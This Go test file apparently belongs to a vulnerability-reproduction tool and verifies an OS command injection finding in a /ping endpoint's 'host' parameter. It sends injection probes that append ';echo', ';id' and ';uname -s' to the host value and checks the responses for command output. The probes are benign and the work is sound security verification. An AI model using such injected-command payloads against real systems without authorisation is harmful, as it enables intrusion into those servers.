// Reproduction for fnd_1daed55f - OS command injection via the `host`
// parameter of GET /ping (CWE-78).
//
// Claim under test: user input reaches a shell, so shell metacharacters are
// honoured and the output of an injected command appears in the response body.
//
// Method: send a benign baseline request, then two injection probes.
//   - ";echo exocomp-probe" reproduces the original scanner evidence verbatim.
//   - ";id" is the definitive proof: a uid/gid string can only come from the
//     execution of a command on the server, it cannot be an echo of our input.
//   - ";uname -s" is a third, independent marker ("Linux").
//
// Non-destructive: only `echo`, `id` and `uname -s` are executed. No file is
// written, nothing is created or deleted on the target.
//
// Run:
//
//	REPRO_TARGET_URL=http://127.0.0.1:18080 go test -v -count=1 ./findings/fnd_1daed55f/...
package cmdinjection

import (
	"net/url"
	"regexp"
	"strings"
	"testing"

	"exocomp-repro/internal/repro"
)

var (
	uidGidRE = regexp.MustCompile(`uid=\d+\([^)]+\)\s+gid=\d+\([^)]+\)`)
	// Marks the injected command output: everything after the ping output line.
	probeMarker = "exocomp-probe"
)

func TestOSCommandInjectionViaPingHost(t *testing.T) {
	base := repro.TargetURL(t)
	repro.RequireReachable(t, base)

	// 1. Baseline: a plain, valid host must NOT contain any injection marker.
	baseline := repro.Get(t, base+"/ping?host=127.0.0.1")
	repro.Log(t, "baseline GET /ping?host=127.0.0.1", baseline)
	if baseline.StatusCode != 200 {
		t.Fatalf("baseline /ping returned %s, expected 200", baseline.Status)
	}
	if !strings.Contains(baseline.Body, "127.0.0.1") {
		t.Errorf("baseline /ping body %q does not contain the pinged host", baseline.Body)
	}
	if strings.Contains(baseline.Body, probeMarker) || strings.Contains(baseline.Body, "uid=") {
		t.Fatalf("baseline already contains injection markers; test setup invalid: %q", baseline.Body)
	}

	// 2. Probe A - exact payload from the finding evidence.
	echoProbe := repro.Get(t, base+"/ping?host="+url.QueryEscape("127.0.0.1;echo "+probeMarker))
	repro.Log(t, "probe A GET /ping?host=127.0.0.1;echo "+probeMarker, echoProbe)

	// 3. Probe B - definitive, non-reflective proof of command execution.
	idProbe := repro.Get(t, base+"/ping?host="+url.QueryEscape("127.0.0.1;id"))
	repro.Log(t, "probe B GET /ping?host=127.0.0.1;id", idProbe)

	// 4. Probe C - independent marker that cannot be derived from our input.
	unameProbe := repro.Get(t, base+"/ping?host="+url.QueryEscape("127.0.0.1;uname -s"))
	repro.Log(t, "probe C GET /ping?host=127.0.0.1;uname -s", unameProbe)

	// --- Evidence artefact -------------------------------------------------
	var ev strings.Builder
	ev.WriteString("fnd_1daed55f - OS command injection via /ping?host=\n")
	ev.WriteString("target: " + base + "\n")
	ev.WriteString("note: only benign commands (echo, id, uname -s) were executed; nothing was written to the target.\n\n")
	ev.WriteString("=== 1) baseline ===\n" + baseline.Dump() + "\n")
	ev.WriteString("=== 2) probe A: 127.0.0.1;echo " + probeMarker + " ===\n" + echoProbe.Dump() + "\n")
	ev.WriteString("=== 3) probe B: 127.0.0.1;id ===\n" + idProbe.Dump() + "\n")
	ev.WriteString("=== 4) probe C: 127.0.0.1;uname -s ===\n" + unameProbe.Dump() + "\n")
	repro.SaveEvidence(t, "fnd_1daed55f_ping_command_injection.txt", ev.String())

	// --- Assertions --------------------------------------------------------
	if echoProbe.StatusCode != 200 {
		t.Errorf("probe A status = %s, expected 200", echoProbe.Status)
	}
	if !strings.Contains(echoProbe.Body, probeMarker) {
		t.Errorf("probe A body %q does not contain the injected marker %q", echoProbe.Body, probeMarker)
	}

	m := uidGidRE.FindString(idProbe.Body)
	if m == "" {
		t.Errorf("probe B body %q does not contain `id` output (uid=/gid=); command execution NOT proven", idProbe.Body)
	} else {
		t.Logf("VERIFIED: injected `id` executed as: %s", m)
	}

	if !strings.Contains(unameProbe.Body, "Linux") {
		t.Errorf("probe C body %q does not contain `uname -s` output", unameProbe.Body)
	}

	if t.Failed() {
		t.Fatalf("fnd_1daed55f NOT reproduced")
	}
	t.Logf("fnd_1daed55f REPRODUCED: unauthenticated OS command execution on /ping?host=")
}

